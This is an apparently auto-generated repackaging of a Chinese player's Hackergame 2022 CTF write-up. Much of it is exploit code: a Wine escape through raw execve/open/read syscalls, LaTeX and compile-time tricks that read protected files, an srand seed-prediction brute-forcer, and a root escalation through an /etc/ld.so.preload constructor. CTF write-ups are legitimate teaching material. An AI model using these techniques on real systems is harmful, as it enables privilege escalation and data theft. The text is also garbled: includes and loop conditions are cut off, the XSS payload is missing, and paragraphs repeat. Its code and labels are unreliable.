# Hackergame 2022 Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-926EAF3833E5BF92`
> Repository: USTC-Hackergame/hackergame2022-writeups
> Original path: players/Ciel/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/Ciel/README.md
> License: custom/see LICENSE
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `xss`
**Platform:** Unknown
**Difficulty:** 

## Description

经典签到题。一开始想改倒计时，但是觉得人口普查不可能这么难，想起了改 param 的优良传统，直接改成 ?result=2022 即可。 flxg: <REDACTED_FLAG> （如果没有 token 好像几乎和前几年一样吧。。。）

## Concept

经典签到题。一开始想改倒计时，但是觉得人口普查不可能这么难，想起了改 param 的优良传统，直接改成 ?result=2022 即可。 flxg: <REDACTED_FLAG> （如果没有 token 好像几乎和前几年一样吧。。。）

## Objective

Reproduce the documented solution for Hackergame 2022 Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Xcaptcha
- 猜数字
- LaTeX 机器人
- 动态数据

## Tools

curl, python, strings, file

## Phases

### analysis: Xcaptcha

经典速算题。写爬虫即可。 flxg: <REDACTED_FLAG>

**Expected:** import re
import sys
import requests

url = 'http://{target_ip}:10047/xcaptcha'
token = <REDACTED_SECRET>'

s = requests.Session()
r = s.get(url, params={'token':token})
r = s.get(url)

matches = re.findall(r'\d+\+\d+', r.text)
r = s.post(url, data=dict(zip(
    [ f'captcha{i+1}' for i in range(3) ], [ eval(x) for x in matches ]
)))

print(r.text)

### analysis: 猜数字

经典数据类型题。这么多位一次猜对的几率太渺茫了（虽然确实有欧皇群友），观察源代码发现如下代码： 考虑到 NaN 的任何比较都返回 False ，前端将 input 标签类型改为 text ，输入 NaN 提交获得 flag 。 flxg: <REDACTED_FLAG>

```java
var isLess = guess  this.number + 1e-6 / 2;
var isPassed = !isLess && !isMore;
var isTalented = isPassed && this.previous.isEmpty();
```

### analysis: LaTeX 机器人

考虑如何用 TeX include 文件，找到 \input 指令，输入 \<REDACTED_FLAG> 抄下 flag 。 flxg1: <REDACTED_FLAG> 第二问不太好搞，因为井号是内置的参数符号，考虑首先退出数学模式。用 \verbatiminput 可以完成操作，但输入插入在正文无法引用宏包，考虑其他方法。想到或许可以规定转义内置字符，找到了 \catcode 指令，通过 在数学模式外将两字符定义为普通字母再行 input 即可抄到 flag 。 flxg2: <REDACTED_FLAG>

Documented artifact:
$$\catcode`#11\catcode`_11\<REDACTED_FLAG>$$

### analysis: 动态数据

动态数据难不难在动态数据，毕竟动态数据也是运行前生成好的，难在权限是 0700 。再三观察评测机实现，没有发现什么大的纰漏，唯一的问题就是编译过程没有降权运行。考虑从编译下手，直接将数据文件 #include 进来，但是 C 中无法识别这种大数 literal ，更别提两个换行分割的了。利用 #include 输出报错信息对系统一顿搜刮，没发现什么有用的东西。试图直接搜刮 flag.py ，发现从 shm 里读出之后直接删了。。。就很emmmm，本题就此卡住。 以「在 C ELF 中包含任意二进制文件」为目的搜了很久，发现一个利用汇编的奇技淫巧，可以直接使用内联汇编 .incbin 包含任意二进制文件。于是解题代码为： 提交得到 flag 。 flxg2: <REDACTED_FLAG>

```text
#include 
#include 
#include 

extern char is[];
asm("is: .incbin \"./data/static.in\"\n.zero 1");
extern char id0[];
asm("id0: .incbin \"./data/dynamic0.in\"\n.zero 1");
extern char id1[];
asm("id1: .incbin \"./data/dynamic1.in\"\n.zero 1");
extern char id2[];
asm("id2: .incbin \"./data/dynamic2.in\"\n.zero 1");
extern char id3[];
asm("id3: .incbin \"./data/dynamic3.in\"\n.zero 1");
extern char id4[];
asm("id4: .incbin \"./data/dynamic4.in\"\n.zero 1");
extern char os[];
asm("os: .incbin \"./data/static.out\"\n.zero 1");
extern char od0[];
asm("od0: .incbin \"./data/dynamic0.out\"\n.zero 1");
extern char od1[];
asm("od1: .incbin \"./data/dynamic1.out\"\n.zero 1");
extern char od2[];
asm("od2: .incbin \"./data/dynamic2.out\"\n.zero 1");
extern char od3[];
asm("od3: .incbin \"./data/dynamic3.out\"\n.zero 1");
extern char od4[];
asm("od4: .incbin \"./data/dynamic4.out\"\n.zero 1");

char buf[1024];
int main() {
    scanf("%s", buf);
    buf[strlen(buf)] = '\n';
    if(0);
    else if(strcmp(buf, is) == 0) puts(os);
    else if(strcmp(buf, id0) == 0) puts(od0);
    else if(strcmp(buf, id1) == 0) puts(od1);
    else if(strcmp(buf, id2) == 0) puts(od2);
    else if(strcmp(buf, id3) == 0) puts(od3);
    else if(strcmp(buf, id4) == 0) puts(od4);
}
```

### analysis: 线路板

下载下来一堆 PCB 板子信息，拖进（刚下的） KiCad 的 Gerber Viewer ，发现 flag 在 F_Cu 层，但被遮盖。 打开文本编辑，发现 L115-L207 有很多形如： 的内容，数量上看大致符合遮罩圈，于是全删掉再打开，得到 flag 。 flxg: <REDACTED_FLAG>

Documented artifact:
G03*
X169900974Y-112903000I-1955987J0D01*
G01*

### analysis: 微积分计算小练习

~~输入姓名 admin ，并做对五道题并提交，即可获得 flag 。~~ 解码一下 URL 里的 base64 ，这里显然传递的只有分数和名字，看到题面里的 Java 和提交时打出来的 UA ，我寻思这难道是 Log4j ？结果一看服务端又是 Python ，看来不得行。 考虑到 headless browser 、放 cookie 、执行脚本、会显示姓名这么多的暗示，合理怀疑 XSS ，试了一下 好像不行，改用 构造姓名 payload ： 其他随意填写，提交得到 flag 。 flxg: <REDACTED_FLAG>

Documented artifact:
a

### analysis: 杯窗鹅影

我发现我很喜欢操作系统题...。Wine 不提供任何沙箱，简单搜搜就知道，手搓点汇编就可以执行 Linux 的系统调用了，由于刚做完下面的「届不到的文件」，满脑子 execve ，先做出来了第二问。 只要搞懂 Linux x64 的系统调用 convention ，好像就是程序语法....基础（？）题？ 下面一排表示先给 r[a-d]x 寄存器赋值，代码里做的实际就是把 rbx 和 rcx 丢进 rdi 和 rsi 符合调用约定，然后一个 syscall 而已。 交叉编译提交得到 flag 。 flxg2: <REDACTED_FLAG> 然后开始搓 open 和 read 调用，代码基本没啥大变化，如下： 交叉编译提交得到 flag 。 flxg1: <REDACTED_FLAG>

Documented artifact:
char *cmd = "/readflag";
char *arg[] = {"readflag"};
int main(void) {
    asm(""
"mov %%rbx, %%rdi\n\t"
"mov %%rcx, %%rsi\n\t"
"syscall"
    :"=r" (cmd)
    : "a" (59), "b" (cmd), "c" (arg), "d" (0));
}

### analysis: 杯窗鹅影 (command 2)

我发现我很喜欢操作系统题...。Wine 不提供任何沙箱，简单搜搜就知道，手搓点汇编就可以执行 Linux 的系统调用了，由于刚做完下面的「届不到的文件」，满脑子 execve ，先做出来了第二问。 只要搞懂 Linux x64 的系统调用 convention ，好像就是程序语法....基础（？）题？ 下面一排表示先给 r[a-d]x 寄存器赋值，代码里做的实际就是把 rbx 和 rcx 丢进 rdi 和 rsi 符合调用约定，然后一个 syscall 而已。 交叉编译提交得到 flag 。 flxg2: <REDACTED_FLAG> 然后开始搓 open 和 read 调用，代码基本没啥大变化，如下： 交叉编译提交得到 flag 。 flxg1: <REDACTED_FLAG>

```text
#include 
char *file = "/flag1";
int desc;
char buf[256];
int main(void) {
    asm(""
"mov %%rbx, %%rdi\n\t"
"mov %%rcx, %%rsi\n\t"
"syscall;"
    :"=a" (desc)
    : "a" (2), "b" (file), "c" (0), "d" (0));
    asm(""
"mov %%rbx, %%rdi\n\t"
"mov %%rcx, %%rsi\n\t"
"syscall;"
    :"=a" (desc)
    : "a" (0), "b" (desc), "c" (buf), "d" (256));
    puts(buf);
}
```

### analysis: 蒙特卡罗轮盘赌

经典(?)攻击 RNG 题。这个题出的是不错，不过也就一层窗户纸。 写过类似代码的同学肯定知道，同一环境下，如果 srand 是定值，生成出来的随机序列是一样的，所以对于一般不需要密码学随机的场合，会用时间戳这个变值进行 srand 。但是问题是这玩意是个整数，而且可以预测，只要复刻一下出题人的环境，就可以预先暴力算出若干种子产生的序列，通过前两次猜错找到对应的序列，直接把对应的后三次填进去。 出题人还加了个 clock 进去，不过一般也就几百，从当前时间开始算个几千就足够了，笔者实测生成后使用的序列是 t+1039 。 败二胜三获得 flag 。 flxg: <REDACTED_FLAG>

```c
#include 
#include 
#include 
#include 

double rand01() { return (double)rand() / RAND_MAX; }

int main() {
	unsigned t = time(0)+300;
	for(unsigned k=0; k0; i--) {
			int M = 0;
			int N = 400000;
			for(int j=0; j<N; j++) {
				double x = rand01();
				double y = rand01();
				if (x*x + y*y < 1)
					M++;
			}
			double pi = (double)M / N * 4;
			if(i==5) {
				sprintf(target, "try/%1.5f-%d", pi, k);  // first guess as filename
				f = fopen(target, "w");
			}
			fprintf(f, "%1.5f\n", pi);
		}
		fclose(f);
		if(k%100==0) printf("%d\n", k);
	}
}
```

### analysis: 惜字如金 - HS384

好玩的密码学（？）。将原程序反惜字如金化复原，会发现 secret 和 secret_sha384 明显都长度不足，需要反推一组匹配的 secret 和 hash ，考虑 secret 长度为 39 ，根据惜字如金规则，原串应符合正则 us+t+c+e?\.ed+u\.c+n+ ，规模不大，打个 DFS 暴搜即可。我们知道数字是不会被缩的，原 hash 中有一段连续数字 62074271866 看枚举的字符串 hash 后是否有这个子串即可判断。得到： 随后正常运行，签名文件即可得到 flag 。 flxg: <REDACTED_FLAG>

Documented artifact:
secret = b'usssttttttce.edddddu.ccccccnnnnnnnnnnnn'
secret_sha384 = 'eccc18f9dbbc4aba825c7d4f9cccce726db1cb0d0babffe47fa170fe33d53bc62074271866a4e4d1325dc27f644fddad'

### analysis: 传达不到的文件（非预期）

只能执行，不能读...就想到了 LD_PRELOAD 能不能提到 setuid 的权呢？于是就搜到了这篇栈溢出，答案是不行，但是往下看有人提到： On a system with glibc, you can preload a library using another supported way: by adding the library into /etc/ld.so.preload. This one doesn't suffer from the restrictions of LD_PRELOAD. \- Ruslan answered May 21, 2019 at 11:27 于是开始操作，不知为啥好像 preload 常见函数没啥用，于是 preload 了一个 constructor 函数。 编译并复制： 打开终端： 得到两个 flag 。 flxg2: <REDACTED_FLAG> flxg1: <REDACTED_FLAG> 按

```c
#include 
#include 
#define _GNU_SOURCE
#include 
#include 

void __attribute__((constructor)) fuck() {
    int c;
    FILE *file;
    file = fopen("/flag2", "r");
    if (file) {
        while ((c = getc(file)) != EOF)
            putchar(c);
        fclose(file);
    }
    chmod("/chall", 0755);
}
```

### analysis: 传达不到的文件（非预期） (command 2)

只能执行，不能读...就想到了 LD_PRELOAD 能不能提到 setuid 的权呢？于是就搜到了这篇栈溢出，答案是不行，但是往下看有人提到： On a system with glibc, you can preload a library using another supported way: by adding the library into /etc/ld.so.preload. This one doesn't suffer from the restrictions of LD_PRELOAD. \- Ruslan answered May 21, 2019 at 11:27 于是开始操作，不知为啥好像 preload 常见函数没啥用，于是 preload 了一个 constructor 函数。 编译并复制： 打开终端： 得到两个 flag 。 flxg2: <REDACTED_FLAG> flxg1: <REDACTED_FLAG> 按

```bash
gcc --shared -s -o rootshell.so shell.c
base64 rootshell.so | xclip -selection c
```

## Source

- Repository: `USTC-Hackergame/hackergame2022-writeups`
- Path: `players/Ciel/README.md`
- Commit: `8dd02cd4a1e1208d9e6e2c2c84953ef85845af07`
- URL: https://github.com/USTC-Hackergame/hackergame2022-writeups/blob/8dd02cd4a1e1208d9e6e2c2c84953ef85845af07/players/Ciel/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
